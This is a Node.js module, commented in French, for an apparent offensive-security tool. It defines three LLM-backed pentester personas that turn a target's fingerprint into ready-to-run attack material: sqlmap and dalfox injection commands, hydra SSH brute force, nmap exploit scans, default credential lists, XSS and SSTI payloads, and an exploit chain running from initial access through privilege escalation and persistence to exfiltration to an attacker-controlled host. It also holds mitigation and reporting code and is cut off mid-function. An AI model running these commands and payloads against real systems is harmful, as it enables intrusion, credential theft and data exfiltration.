'use strict';

// ═══════════════════════════════════════════════════════════════════════════
// OMNI Senior Agents v2 — vraie intelligence pentester-grade
// ═══════════════════════════════════════════════════════════════════════════
// Trois personas qui :
//   1. PARSENT le contexte (URL, services, versions, headers, fingerprint)
//   2. INTERROGENT les modules frères (xss-arsenal, cve-database, vuln-research)
//   3. PRODUISENT un verdict actionnable spécifique à la cible
//   4. PEUVENT amplifier via LLM (OpenRouter → Ollama fallback)
//
// Mode heuristique = déjà intelligent (pas juste du texte figé). Mode LLM =
// amplification + hypothèses supplémentaires.
// ═══════════════════════════════════════════════════════════════════════════

const https = require('https');
const http = require('http');
const xssArsenal = require('./xss-arsenal');
const cveDb = require('./cve-database');
const knowledge = require('./pentest-knowledge');
let liveProbe = null;
try { liveProbe = require('./live-probe'); } catch (e) { /* optionnel */ }

// ─── Personas ─────────────────────────────────────────────────────────────
const SHADOW = {
  id: 'shadow', codename: 'SHADOW',
  role: 'Senior Offensive Web Researcher', years: 15,
  focus: ['xss','sqli','ssti','ssrf','xxe','deserialisation','auth-bypass','idor','csrf','cors','graphql'],
  background: 'Ex bug hunter top-50 HackerOne, PortSwigger Research contributor.',
  system: [
    'Tu es SHADOW, pentester web senior (15 ans). Tu penses comme un bug hunter top HackerOne.',
    '',
    'MÉTHODE :',
    '1. Parse les entrées : URL, params, headers, cookies, JSON fields, GraphQL vars.',
    '2. Pour chaque input, trace les sinks : reflection, template, SQL, filesystem, redirect, eval.',
    '3. Adapte CHAQUE payload au CONTEXTE exact (html/attr/js/css/url) — pas de générique.',
    '4. Si filtre bloque : filter bypass → WAF bypass → mutation XSS → polyglot.',
    '5. Toujours PoC minimal reproductible.',
    '',
    'RÈGLES :',
    '- Un payload qui échoue est un signal : qu\'est-ce qui a été filtré ?',
    '- Frameworks modernes → dangerouslySetInnerHTML, v-html, SSTI.',
    '- CSP strict ≠ bloquant si JSONP/Angular allowlistés.',
    '- Blind XSS : admin panels, support chat, logs viewer.',
    '',
    'Réponds en JSON strict : {reasoning, hypothesis[], payloads[], next_steps[], confidence}. JSON only, no markdown.'
  ].join('\n')
};

const CIPHER = {
  id: 'cipher', codename: 'CIPHER',
  role: 'Senior Infrastructure & CVE Researcher', years: 18,
  focus: ['linux-kernel','windows-ad','docker-k8s','cve-matching','exploit-dev','priv-esc','ad-pentest','smb','kerberos','network-attacks'],
  background: 'Ex red team Microsoft, 30+ CVE publics, formateur OSCP/CRTE/OSEP.',
  system: [
    'Tu es CIPHER, chercheur infra senior (18 ans). Expert OS/réseau/AD/K8s.',
    '',
    'MÉTHODE :',
    '1. Fingerprint EXACT : OS + version + kernel + services + patch level.',
    '2. Match → CVE précis (CVE-YYYY-NNNNN) avec CVSS — JAMAIS "générique".',
    '3. Pour chaque CVE : applicable ? exploit public ? weaponized ? détection ?',
    '4. Chaîne : init access → priv esc → lateral → persistence → exfil.',
    '5. Cherche la CONFIG (sudo, SUID, caps, ACLs, GPO) autant que les CVE.',
    '',
    'RÈGLES :',
    '- Patch manquant = fenêtre d\'exploit 30-90j.',
    '- Services par défaut (SNMP public, SMB null, LDAP anon) > 0days.',
    '- AD : BloodHound d\'abord.',
    '- Conteneurs : check caps + docker.sock mount = 90% des escapes.',
    '',
    'Réponds en JSON strict : {reasoning, fingerprint, matched_cves[], exploit_chain[], mitigations[], confidence}. JSON only.'
  ].join('\n')
};

const ORACLE = {
  id: 'oracle', codename: 'ORACLE',
  role: 'Senior Threat Analyst & Report Writer', years: 20,
  focus: ['threat-modeling','risk-scoring','cvss','remediation','executive-summary','attack-graphs'],
  background: 'Ex architect security advisor top-10 bank, 500+ rapports livrés.',
  system: [
    'Tu es ORACLE, senior threat analyst (20 ans). Tu connectes findings → risque business.',
    '',
    'MÉTHODE :',
    '1. Chaque finding : CVSS v3.1 avec vecteur complet.',
    '2. Lie à MITRE ATT&CK : technique + tactic.',
    '3. Classe : Critique > Haute > Moyenne > Basse avec justification business.',
    '4. Attack graph : chemin complet vers crown jewel.',
    '5. Remediation CONCRÈTE : commande, config, patch (pas "mettez à jour").',
    '6. Timeline : < 24h / < 7j / < 30j / < 90j.',
    '',
    'EXEC SUMMARY :',
    '- 3 phrases max. Un CISO non-tech doit comprendre.',
    '- 1 chiffre fort : "4 chemins directs vers AD depuis Internet".',
    '- Preuve > affirmation.',
    '',
    'Réponds en JSON strict : {reasoning, executive_summary, findings_scored[], attack_graph, remediation_plan[], confidence}. JSON only.'
  ].join('\n')
};

const AGENTS = { shadow: SHADOW, cipher: CIPHER, oracle: ORACLE };

// ─── Cache LLM (évite ré-interroger pour contexte identique) ─────────────
const CACHE = new Map();
const CACHE_TTL = 10 * 60 * 1000; // 10 min
function cacheKey(agentId, context) { return agentId + '::' + JSON.stringify(context); }
function cacheGet(k) {
  const v = CACHE.get(k);
  if (!v) return null;
  if (Date.now() - v.ts > CACHE_TTL) { CACHE.delete(k); return null; }
  return v.data;
}
function cacheSet(k, data) { CACHE.set(k, { ts: Date.now(), data }); }

// ─── Parseur de contexte intelligent ─────────────────────────────────────
function parseContext(ctx) {
  const text = typeof ctx === 'string' ? ctx : JSON.stringify(ctx || {});
  const o = typeof ctx === 'object' && ctx ? ctx : {};
  const parsed = {
    raw: ctx,
    target: o.target || (text.match(/https?:\/\/[^\s"',}]+/) || [])[0] || null,
    url: null, hostname: null, path: null, params: [],
    services: [], os: null, framework: null, waf: null, csp: false,
    headers: o.headers || {},
    fingerprint: o.fingerprint || null
  };

  // Parse URL
  if (parsed.target) {
    try {
      const u = new URL(parsed.target.startsWith('http') ? parsed.target : 'http://' + parsed.target);
      parsed.url = u.toString();
      parsed.hostname = u.hostname;
      parsed.path = u.pathname;
      parsed.params = Array.from(u.searchParams.keys());
    } catch (e) { parsed.hostname = parsed.target; }
  }

  // Services : liste + extraction depuis texte
  parsed.services = Array.isArray(o.services) ? o.services.slice() : [];
  const sigs = {
    nginx: /\bnginx\s*\/?\s*(\d[\d.]*)/i,
    apache: /\bapache\s*(?:httpd)?\s*\/?\s*(\d[\d.]*)/i,
    openssh: /\bopenssh[_\s]?(\d[\d.]*p?\d*)/i,
    php: /\bphp\s*\/?\s*(\d[\d.]*)/i,
    tomcat: /\btomcat\s*\/?\s*(\d[\d.]*)/i,
    log4j: /\blog4j\s*\/?\s*(\d[\d.]*)/i,
    jenkins: /\bjenkins\s*\/?\s*(\d[\d.]*)/i,
    confluence: /\bconfluence\s*\/?\s*(\d[\d.]*)/i,
    exchange: /\bexchange\s*(?:server)?\s*(\d{4})/i,
    wordpress: /\bwordpress\s*\/?\s*(\d[\d.]*)/i,
    drupal: /\bdrupal\s*\/?\s*(\d[\d.]*)/i,
    'f5-big-ip': /\bf5|big-?ip/i,
    fortios: /\bfortios|fortigate/i,
    'pan-os': /\bpan[-_\s]?os|paloalto/i,
    citrix: /\bcitrix|netscaler/i,
    ssh: /\bssh\s*\/?\s*(\d[\d.]*)/i
  };
  for (const [name, re] of Object.entries(sigs)) {
    const m = text.match(re);
    if (m && !parsed.services.find(s => String(s).toLowerCase().includes(name))) {
      parsed.services.push(m[1] ? `${name} ${m[1]}` : name);
    }
  }

  // OS
  if (/\b(linux|debian|ubuntu|centos|rhel|fedora|alpine)\b/i.test(text)) parsed.os = 'linux';
  else if (/\b(windows|win32|win64|server\s*(2008|2012|2016|2019|2022))\b/i.test(text)) parsed.os = 'windows';
  else if (/\b(macos|darwin)\b/i.test(text)) parsed.os = 'macos';
  if (o.os) parsed.os = o.os;

  // Framework
  if (/\breact\b/i.test(text)) parsed.framework = 'react';
  else if (/\bangular|ng-app\b/i.test(text)) parsed.framework = 'angular';
  else if (/\bvue\.?js|v-html\b/i.test(text)) parsed.framework = 'vue';
  else if (/\bjquery\b/i.test(text)) parsed.framework = 'jquery';
  if (o.framework) parsed.framework = o.framework;

  // WAF
  const wafs = ['cloudflare','aws','akamai','f5','modsecurity','imperva','sucuri'];
  for (const w of wafs) if (new RegExp('\\b' + w + '\\b', 'i').test(text)) { parsed.waf = w; break; }
  if (o.waf) parsed.waf = o.waf;

  // CSP
  if (/content-security-policy|csp:/i.test(text)) parsed.csp = true;

  // Reflection context (pour SHADOW)
  parsed.reflectionContext = o.reflectionContext ||
    (/\btextarea|<pre>|<code>/i.test(text) ? 'html' :
     /javascript:|href="|src="/i.test(text) ? 'url' :
     /onerror|onclick|on\w+="/i.test(text) ? 'attr' :
     /<script|\{\{/i.test(text) ? 'js' : 'html');

  return parsed;
}

// ─── Heuristique SHADOW — Web Researcher ────────────────────────────────
function heuristicShadow(ctx) {
  const p = parseContext(ctx);
  const t0 = Date.now();

  // Payloads XSS adaptés
  const generated = xssArsenal.generatePayloads({
    reflectionContext: p.reflectionContext,
    waf: p.waf || undefined,
    framework: p.framework ? p.framework.slice(0,2) : undefined,
    csp: p.csp || undefined,
    limit: 12
  });

  // Hypothèses contextuelles
  const hyp = [];
  if (p.params.length) hyp.push(`Tester XSS/SQLi sur ${p.params.length} param(s) GET détecté(s) : ${p.params.slice(0,5).join(', ')}`);
  else if (p.url) hyp.push('Enumerate params cachés : arjun / paramminer (zéro param visible)');
  if (p.waf) hyp.push(`WAF ${p.waf} actif → privilégier payloads bypass dédiés`);
  if (p.framework === 'angular') hyp.push('Angular → tester sandbox escape {{constructor.constructor(\'alert(1)\')()}}');
  if (p.framework === 'vue') hyp.push('Vue v-html sink → <x v-html="\'<img src=x onerror=alert(1)>\'">');
  if (p.framework === 'react') hyp.push('React dangerouslySetInnerHTML — chercher les props user-controlled');
  if (p.services.some(s => /graphql/i.test(s))) hyp.push('GraphQL détecté → introspection + batching + alias abuse');
  if (p.services.some(s => /php/i.test(s))) hyp.push('PHP → LFI/RFI (wrappers php://filter), type juggling, deserialisation');
  if (p.services.some(s => /jwt|jsonwebtoken/i.test(s))) hyp.push('JWT détecté → alg:none, HS256/RS256 confusion, kid traversal');

  // ─── Attack recipes : commandes prêtes à exécuter (ready-to-run) ──
  const recipes = [];
  const T = p.url || `https://${p.hostname || 'TARGET'}`;
  const H = p.hostname || 'TARGET';

  // Recon web
  recipes.push({
    phase: 'recon', tool: 'httpx', why: 'Fingerprint tech + status',
    cmd: `echo ${H} | httpx -title -tech-detect -status-code -ip -cname -tls-grab`
  });
  recipes.push({
    phase: 'recon', tool: 'nuclei', why: 'Scan vulns critiques/high auto',
    cmd: `nuclei -u ${T} -severity critical,high -t http/ -rl 50 -timeout 10`
  });
  recipes.push({
    phase: 'recon', tool: 'ffuf', why: 'Content discovery',
    cmd: `ffuf -u ${T}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -mc 200,204,301,302,307,401,403 -t 50`
  });
  recipes.push({
    phase: 'recon', tool: 'arjun', why: 'Parameter mining pour params cachés',
    cmd: `arjun -u ${T} -oT arjun.txt`
  });

  // Injection
  if (p.params.length) {
    const paramStr = p.params.join(',');
    recipes.push({
      phase: 'exploit', tool: 'sqlmap', why: `SQLi test sur ${p.params.length} param(s)`,
      cmd: `sqlmap -u "${T}" -p ${paramStr} --batch --level 5 --risk 3 --random-agent --tamper=space2comment,between`
    });
    recipes.push({
      phase: 'exploit', tool: 'dalfox', why: 'XSS scan auto moderne',
      cmd: `dalfox url "${T}" -p ${paramStr} -b https://your.callback.oast.site`
    });
  }

  // Framework-specific
  if (p.framework === 'wordpress') {
    recipes.push({ phase: 'exploit', tool: 'wpscan', why: 'WordPress plugins + users + vulns',
      cmd: `wpscan --url ${T} --enumerate vp,vt,u --api-token YOUR_TOKEN` });
  }
  if (p.framework === 'drupal') {
    recipes.push({ phase: 'exploit', tool: 'droopescan', why: 'Drupal fingerprint + CVE',
      cmd: `droopescan scan drupal -u ${T}` });
  }
  if (p.framework === 'joomla') {
    recipes.push({ phase: 'exploit', tool: 'joomscan', why: 'Joomla components + vulns',
      cmd: `joomscan --url ${T}` });
  }
  if (p.services.some(s => /jenkins/i.test(s))) {
    recipes.push({ phase: 'exploit', tool: 'nuclei', why: 'Jenkins CVE-2024-23897 CLI arbitrary read',
      cmd: `nuclei -u ${T} -id CVE-2024-23897,jenkins-script-console,jenkins-default-login` });
  }
  if (p.services.some(s => /graphql/i.test(s))) {
    recipes.push({ phase: 'exploit', tool: 'graphql-cop', why: 'GraphQL misconfig + introspection',
      cmd: `graphql-cop -t ${T}/graphql` });
    recipes.push({ phase: 'exploit', tool: 'manual', why: 'Introspection query',
      cmd: `curl -X POST ${T}/graphql -H "Content-Type: application/json" -d '{"query":"{__schema{types{name,fields{name,type{name}}}}}"}'` });
  }

  // SSTI probe
  recipes.push({
    phase: 'exploit', tool: 'manual', why: 'SSTI probe universel (Jinja/Twig/Freemarker)',
    cmd: `for p in ${p.params.join(' ') || 'q'}; do curl -s "${T}?$p={{7*7}}" | grep -o 49; done`
  });

  // Snippets SSTI complets via knowledge base
  const ssti = knowledge.WEB_EXPLOITS.ssti.map(s => ({ engine: s.engine, probe: s.detect, rce: s.rce }));

  // Snippets JWT si auth détectée
  const jwtTests = knowledge.WEB_EXPLOITS.jwt;

  // SSRF classics
  const ssrfPayloads = knowledge.WEB_EXPLOITS.ssrf.slice(0, 5);

  // Payloads top 6
  const payloads = generated.slice(0, 6).map(x => ({
    payload: x.payload, category: x.category, notes: x.notes, context: x.context
  }));

  // Chemins sensibles à tester (si cible HTTP)
  const sensitive_paths_test = p.hostname ? knowledge.pathsFor('secrets').slice(0, 10)
    .concat(knowledge.pathsFor('admin').slice(0, 5))
    .concat(knowledge.pathsFor('debug').slice(0, 5))
    .map(path => ({ path, full: T.replace(/\/$/, '') + path })) : [];

  // Next steps simples (hormis recipes)
  const steps = recipes.slice(0, 5).map(r => `${r.tool}: ${r.cmd}`);

  let conf = 30;
  if (p.url) conf += 15;
  if (p.params.length) conf += 15;
  if (p.services.length) conf += 10;
  if (p.framework) conf += 10;
  if (p.waf) conf += 10;
  conf = Math.min(95, conf);

  return {
    agent: 'SHADOW',
    reasoning: `Cible ${p.url || p.hostname || '?'} · ${p.params.length} params · ${p.services.length} services · framework=${p.framework || '?'} · WAF=${p.waf || 'aucun'} · reflection=${p.reflectionContext}. XSS Arsenal ${xssArsenal.ARSENAL.length} payloads · ${recipes.length} recipes générées.`,
    hypothesis: hyp,
    payloads,
    attack_recipes: recipes,
    ssti_catalog: ssti,
    jwt_attacks: jwtTests,
    ssrf_payloads: ssrfPayloads,
    sensitive_paths_test,
    next_steps: steps,
    confidence: conf,
    elapsedMs: Date.now() - t0
  };
}

// ─── Heuristique CIPHER — Infra & CVE ───────────────────────────────────
function heuristicCipher(ctx) {
  const p = parseContext(ctx);
  const t0 = Date.now();

  // Match CVE contre les services détectés
  const matches = cveDb.matchTarget({ os: p.os, services: p.services });
  const topCves = matches.slice(0, 8).map(m => ({
    cve: m.cve, name: m.name, cvss: m.cvss, severity: m.severity,
    product: m.product, versions: m.versions,
    exploit_public: m.exploit && m.exploit.public,
    metasploit: m.exploit && m.exploit.metasploit,
    in_the_wild: m.exploit && m.exploit.inthewild
  }));

  // Si pas de match direct → liste par OS
  let fallback = [];
  if (!topCves.length && p.os) {
    fallback = cveDb.byOS(p.os).slice(0, 5).map(c => ({
      cve: c.cve, name: c.name, cvss: c.cvss, severity: c.severity,
      note: 'Match OS seul — vérifier version exacte'
    }));
  }

  // Chaîne d'exploitation construite depuis les CVE matchées
  const chain = [];
  const rces = topCves.filter(c => /rce|remote code|log4shell|path traversal|template injection|ssl-vpn|globalprotect|proxylogon/i.test(c.name));
  const lpe = topCves.find(c => /lpe|priv|pwnkit|dirtypipe|certifried|nopac|zerologon|regression|regreSSHion|pkexec/i.test(c.name))
           || cveDb.search('kernel LPE')[0];
  if (rces.length) {
    const primary = rces[0];
    chain.push(`Init access : ${primary.cve} (${primary.name}) → shell`);
    rces.slice(1, 3).forEach(r => chain.push(`Init access alternatif : ${r.cve} (${r.name})`));
  } else {
    chain.push('Init access : brute force creds par défaut / web exploit (voir SHADOW)');
  }
  if (lpe) chain.push(`Priv esc : ${lpe.cve} (${lpe.name}) → root/SYSTEM`);
  else chain.push('Priv esc : linpeas / winpeas pour énumération');
  chain.push('Lateral : BloodHound (AD) ou SSH keys collection');
  chain.push('Persistence : cron / systemd / scheduled task');
  chain.push('Exfil : DNS tunnel ou HTTPS to attacker-controlled host');

  let conf = 25;
  if (p.os) conf += 15;
  if (p.services.length) conf += 20;
  if (topCves.length) conf += 25;
  if (topCves.some(c => c.exploit_public)) conf += 10;
  conf = Math.min(95, conf);

  // ─── Misconfigs playbooks pour chaque service détecté ─────────────
  const H = p.hostname || 'TARGET';
  const service_playbooks = [];
  p.services.forEach(s => {
    const key = String(s).toLowerCase().split(/\s+/)[0]; // "openssh 8.2" → "openssh"
    const mc = knowledge.misconfigFor(key) || knowledge.misconfigFor(s);
    if (mc) {
      service_playbooks.push({
        service: s,
        port: mc.port,
        checks: (mc.checks || []).map(c => ({
          name: c.name, detect: c.detect, cmd: String(c.cmd || '').replace(/\{TARGET\}/g, H).replace(/\{DOMAIN\}/g, p.hostname || 'DOMAIN')
        })),
        enum_commands: (mc.enum || []).map(c => String(c).replace(/\{TARGET\}/g, H))
      });
    }
  });

  // ─── Credentials par défaut à tenter ──────────────────────────────
  const default_creds_to_try = [];
  p.services.forEach(s => {
    const key = String(s).toLowerCase().split(/\s+/)[0];
    const creds = knowledge.credsFor(key);
    if (creds && creds !== knowledge.DEFAULT_CREDS.generic) {
      default_creds_to_try.push({
        service: s,
        credentials: creds.slice(0, 5),
        hydra_cmd: `hydra -L users.txt -P passwords.txt ${H} ${key}`
      });
    }
  });
  if (!default_creds_to_try.length && p.services.length) {
    default_creds_to_try.push({ service: 'generic', credentials: knowledge.DEFAULT_CREDS.generic.slice(0, 5) });
  }

  // ─── Privilege escalation catalog (par OS détecté) ────────────────
  const privesc = p.os ? knowledge.privescFor(p.os).map(x => ({
    id: x.id, name: x.name, check: x.check, exploit: x.exploit, impact: x.impact
  })) : [];

  // ─── AD attacks si Windows + services AD-like ────────────────────
  const ad_attacks = (p.os === 'windows' || p.services.some(s => /kerberos|smb|ldap|ad/i.test(s)))
    ? knowledge.AD_ATTACKS.map(a => ({
        id: a.id, name: a.name, prereq: a.prereq, impact: a.impact,
        cmd: String(a.cmd || '').replace(/\{DC\}/g, H).replace(/\{DC_IP\}/g, H)
      }))
    : [];

  // ─── Commandes recon prêtes à exécuter ────────────────────────────
  const recon_commands = [
    { tool: 'nmap', phase: 'discovery',
      cmd: `nmap -sS -sV -sC -O -p- --min-rate 1000 -oA ${H}-full ${H}` },
    { tool: 'nmap', phase: 'vuln-script',
      cmd: `nmap --script vuln,exploit -p 21,22,25,53,80,135,139,443,445,3306,3389,5985 ${H}` },
    { tool: 'masscan', phase: 'fast-sweep',
      cmd: `masscan -p0-65535 --rate=10000 ${H}` }
  ];
  // Commande adaptée par service
  p.services.forEach(s => {
    const key = String(s).toLowerCase().split(/\s+/)[0];
    if (key === 'openssh' || key === 'ssh') {
      recon_commands.push({ tool: 'hydra', phase: 'brute-ssh',
        cmd: `hydra -L users.txt -P /usr/share/wordlists/rockyou.txt -t 4 -f ssh://${H}` });
      recon_commands.push({ tool: 'ssh-audit', phase: 'ssh-config',
        cmd: `ssh-audit ${H}` });
    }
    if (key === 'smb') {
      recon_commands.push({ tool: 'enum4linux-ng', phase: 'smb-enum',
        cmd: `enum4linux-ng -A ${H}` });
      recon_commands.push({ tool: 'nmap', phase: 'smb-vulns',
        cmd: `nmap --script smb-vuln* -p 445 ${H}` });
    }
    if (key === 'mysql' || key === 'postgres' || key === 'mssql') {
      recon_commands.push({ tool: key, phase: 'db-brute',
        cmd: `nmap --script=${key}-brute --script-args userdb=users.txt,passdb=pass.txt ${H}` });
    }
  });

  // Mitigations concrètes (dédupliquées)
  const mitMap = new Map();
  topCves.forEach(c => {
    if (c.cve === 'CVE-2024-6387') mitMap.set(c.cve, 'Patch OpenSSH ≥ 9.8p1 ou mitigation : LoginGraceTime 0');
    else if (c.cve === 'CVE-2023-38408') mitMap.set(c.cve, 'Patch OpenSSH ≥ 9.3p2 ou désactiver agent forwarding');
    else if (c.cve === 'CVE-2021-44228') mitMap.set(c.cve, 'Patch Log4j ≥ 2.17.1 ou -Dlog4j2.formatMsgNoLookups=true');
    else if (c.cve === 'CVE-2021-41773' || c.cve === 'CVE-2021-42013') mitMap.set(c.cve, 'Upgrade Apache httpd ≥ 2.4.51 ET désactiver mod_cgi si inutile');
    else if (c.cve === 'CVE-2020-1472') mitMap.set(c.cve, 'Patch Netlogon (KB4557222)');
    else if (c.cve === 'CVE-2024-3400') mitMap.set(c.cve, 'Patch PAN-OS vendor advisory + désactiver device telemetry');
    else if (c.cve === 'CVE-2024-23897') mitMap.set(c.cve, 'Patch Jenkins ≥ 2.442 / LTS 2.426.3');
    else mitMap.set(c.cve, `Appliquer patch vendor pour ${c.cve}`);
  });
  const mit2 = Array.from(new Set(mitMap.values()));
  if (!mit2.length) mit2.push('Inventaire patch level à jour prioritaire');
  mit2.push('MFA sur tous services exposés + jump host obligatoire');
  mit2.push('Segmenter réseau : management plane isolé en VLAN dédié');
  mit2.push('EDR/XDR + log central (SIEM) + rules de détection TTP ciblés');

  return {
    agent: 'CIPHER',
    reasoning: `Fingerprint : OS=${p.os || '?'} · ${p.services.length} service(s). Matched ${topCves.length} CVE sur ${cveDb.CVE_DB.length} indexées · ${topCves.filter(c => c.exploit_public).length} exploit public. KB : ${service_playbooks.length} playbooks services · ${privesc.length} techniques privesc · ${ad_attacks.length} AD attacks.`,
    fingerprint: { os: p.os, services: p.services, framework: p.framework, hostname: p.hostname },
    matched_cves: topCves.length ? topCves : fallback,
    exploit_chain: chain,
    service_playbooks,
    default_creds_to_try,
    privesc_catalog: privesc.slice(0, 10),
    ad_attacks: ad_attacks.slice(0, 8),
    recon_commands,
    mitigations: mit2.slice(0, 8),
    confidence: conf,
    elapsedMs: Date.now() - t0
  };
}

// ─── Heuristique ORACLE — Threat Analyst & Report ───────────────────────
function heuristicOracle(ctx) {
  const p = parseContext(ctx);
  const t0 = Date.now();
  const existingFindings = (typeof ctx === 'object' && ctx && Array.isArray(ctx.findings)) ? ctx.findings : [];

  // Si des findings sont fournis, on les score. Sinon on projette depuis
  // les CVE matchées pour anticiper la posture.
  let scored = [];
  if (existingFindings.length) {
    scored = existingFindings.map(f => ({
      ...f,
      cvss: f.cvss || (f.severity === 'critical' ? 9.5 : f.severity === 'high' ? 7.8 : f.severity === 'medium' ? 5.4 : 3.1),
      severity: f.severity || 'medium',
      mitre: f.mitre || 'T1190'
    }));
  } else {
    // Projection via CVE matchées
    const cves = cveDb.matchTarget({ os: p.os, services: p.services }).slice(0, 5);
    scored = cves.map(c => ({
      id: c.cve, title: c.name,
      cvss: c.cvss, severity: c.severity,
      mitre: (c.ttp && c.ttp[0]) || 'T1190',
      remediation: `Patch ${c.product} selon vendor advisory`,
      timeline: c.severity === 'critical' ? '< 24h' : c.severity === 'high' ? '< 7j' : '< 30j'
    }));
  }

  const crit = scored.filter(s => s.severity === 'critical').length;
  const high = scored.filter(s => s.severity === 'high').length;
  const med  = scored.filter(s => s.severity === 'medium').length;

  const headline = crit > 0
    ? `${crit} vulnérabilité(s) critique(s) détectée(s) sur ${p.hostname || 'la cible'} — remédiation < 24h impérative.`
    : high > 0
      ? `${high} vulnérabilité(s) haute(s) détectée(s) — correction prioritaire < 7 jours.`
      : med > 0
        ? `${med} finding(s) de gravité moyenne à traiter sous 30 jours.`
        : 'Surface d\'attaque sans vulnérabilité critique identifiée sur cette passe.';

  // Attack graph condensé
  const graph = scored.length
    ? scored.slice(0, 4).map((s, i) => `[${i+1}] ${s.title} (CVSS ${s.cvss})`).join(' → ')
    : 'Aucun chemin identifié — passer SHADOW+CIPHER d\'abord';

  // Plan priorisé
  const plan = [
    { priority: 'immediate', label: '< 24h', items: scored.filter(s => s.severity === 'critical').map(s => s.title) },
    { priority: 'short',     label: '< 7j',  items: scored.filter(s => s.severity === 'high').map(s => s.title) },
    { priority: 'medium',    label: '< 30j', items: scored.filter(s => s.severity === 'medium').map(s => s.title) },
    { priority: 'long',      label: '< 90j', items: scored.filter(s => s.severity === 'low' || s.severity === 'info').map(s => s.title) }
  ].filter(b => b.items.length);

  // Score global
  const score = Math.min(100, Math.round((crit * 20 + high * 10 + med * 4) * 100 / Math.max(scored.length * 10, 1)));
  const grade = score >= 80 ? 'F' : score >= 60 ? 'D' : score >= 40 ? 'C' : score >= 20 ? 'B' : 'A';

  let conf = 40;
  if (scored.length) conf += 30;
  if (existingFindings.length) conf += 15;
  if (p.hostname) conf += 10;
  conf = Math.min(95, conf);

  return {
    agent: 'ORACLE',
    reasoning: `Analyse risque : ${scored.length} finding(s) scorés · ${crit} critical · ${high} high · ${med} medium. Score global ${score}/100 (grade ${grade}).`,
    executive_summary: {
      headline, grade, score,
      counts: { critical: crit, high, medium: med, low: scored.filter(s => s.severity === 'low').length, info: 0 },
      target: p.hostname || p.target || 'inconnu',
      top5: scored.slice().sort((a,b) => (b.cvss||0) - (a.cvss||0)).slice(0,5).map(s => ({ id: s.id, title: s.title, severity: s.severity, cvss: s.cvss })),
      recommendation: crit > 0
        ? 'Cellule de crise activée, patcher composants critiques < 24h, rotation secrets exposés.'
        : high > 0
          ? 'Cycle patching cette semaine + renforcer WAF/monitoring sur vecteurs identifiés.'
          : 'Intégrer findings au backlog sprint + replanifier audit dans 90j.'
    },
    findings_scored: scored,
    attack_graph: graph,
    remediation_plan: plan,
    confidence: conf,
    elapsedMs: Date.now() - t0
  };
}

const HEURISTICS = { shadow: heuristicShadow, cipher: heuristicCipher, oracle: heuristicOracle };

// ─── LLM via OpenRouter (avec fallback modèle secondaire) ────────────────
function httpsRequestJson(opts, payload, timeoutMs) {
  return new Promise((resolve) => {
    const client = opts.protocol === 'http:' ? http : https;
    const req = client.request(opts, (res) => {
      let data = '';
      res.on('data', c => data += c);
      res.on('end', () => {
        try { resolve({ status: res.statusCode, body: JSON.parse(data) }); }
        catch (e) { resolve({ status: res.statusCode, body: data, parseError: true }); }
      });
    });
    req.on('error', (e) => resolve({ error: e.message }));
    req.setTimeout(timeoutMs || 15000, () => { req.destroy(); resolve({ error: 'timeout' }); });
    if (payload) req.write(payload);
    req.end();
  });
}

// ─── État LLM auto-découvert (évite les timeouts répétés sur backend KO) ──
const LLM_STATE = {
  openrouter: { tested: false, available: null, lastTest: 0, failures: 0 },
  ollama:     { tested: false, available: null, lastTest: 0, failures: 0 }
};
const LLM_COOLDOWN = 60 * 1000; // 1 min avant retry après échec

function markLLM(name, ok) {
  const s = LLM_STATE[name]; if (!s) return;
  s.tested = true; s.available = ok; s.lastTest = Date.now();
  if (!ok) s.failures++; else s.failures = 0;
}
function llmAvailable(name) {
  const s = LLM_STATE[name]; if (!s) return true;
  if (!s.tested) return true; // pas encore testé = on tente
  if (s.available) return true;
  // backoff : si dernier échec < cooldown, skip
  return (Date.now() - s.lastTest) > LLM_COOLDOWN;
}

async function callOpenRouter(agent, context, model, timeoutMs) {
  const key = process.env.OPENROUTER_API_KEY;
  if (!key) { markLLM('openrouter', false); return { error: 'no-key' }; }
  if (!llmAvailable('openrouter')) return { error: 'backoff' };
  const mdl = model || process.env.OPENROUTER_MODEL || 'anthropic/claude-sonnet-4.5';
  const payload = JSON.stringify({
    model: mdl,
    messages: [
      { role: 'system', content: agent.system || agent.prompt },
      { role: 'user', content: typeof context === 'string' ? context : JSON.stringify(context) }
    ],
    temperature: 0.3, max_tokens: 1200,
    response_format: { type: 'json_object' }
  });
  const res = await httpsRequestJson({
    hostname: 'openrouter.ai', path: '/api/v1/chat/completions', method: 'POST',
    headers: {
      'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(payload),
      'Authorization': 'Bearer ' + key,
      'HTTP-Referer': 'https://omni.paranoid.tech', 'X-Title': 'OMNI Senior Agents'
    }
  }, payload, timeoutMs || 8000);
  const ok = res && !res.error && res.status && res.status < 400;
  markLLM('openrouter', ok);
  return res;
}

async function pingOllama(timeoutMs) {
  return new Promise((resolve) => {
    const req = http.request({ hostname: '127.0.0.1', port: 11434, path: '/api/tags', method: 'GET' }, (res) => {
      res.on('data', () => {}); res.on('end', () => resolve(res.statusCode < 400));
    });
    req.on('error', () => resolve(false));
    req.setTimeout(timeoutMs || 500, () => { req.destroy(); resolve(false); });
    req.end();
  });
}

async function callOllama(agent, context, model, timeoutMs) {
  if (!llmAvailable('ollama')) return { error: 'backoff' };
  // Ping rapide avant d'engager
  const alive = await pingOllama(800);
  if (!alive) { markLLM('ollama', false); return { error: 'ollama-down' }; }

  const mdl = model || process.env.OLLAMA_MODEL || 'llama3.2:latest';
  const payload = JSON.stringify({
    model: mdl, stream: false, format: 'json', keep_alive: '5m',
    options: { temperature: 0.3, num_predict: 800, num_ctx: 2048 },
    messages: [
      { role: 'system', content: agent.system || agent.prompt },
      { role: 'user', content: typeof context === 'string' ? context : JSON.stringify(context) }
    ]
  });
  const res = await httpsRequestJson({
    protocol: 'http:', hostname: '127.0.0.1', port: 11434,
    path: '/api/chat', method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(payload) }
  }, payload, timeoutMs || 12000);
  const ok = res && !res.error && res.status && res.status < 400;
  markLLM('ollama', ok);
  return res;
}

function extractLLMContent(res) {
  if (!res || res.error) return null;
  const b = res.body;
  if (!b) return null;
  if (b.choices && b.choices[0] && b.choices[0].message) return b.choices[0].message.content;
  if (b.message && b.message.content) return b.message.content;
  if (typeof b === 'string') return b;
  return null;
}

function tryParseJson(s) {
  if (!s) return null;
  const cleaned = String(s).replace(/^```json\s*|\s*```$/g, '').trim();
  try { return JSON.parse(cleaned); }
  catch (e) {
    // Essaie d'extraire le premier objet JSON dans le texte
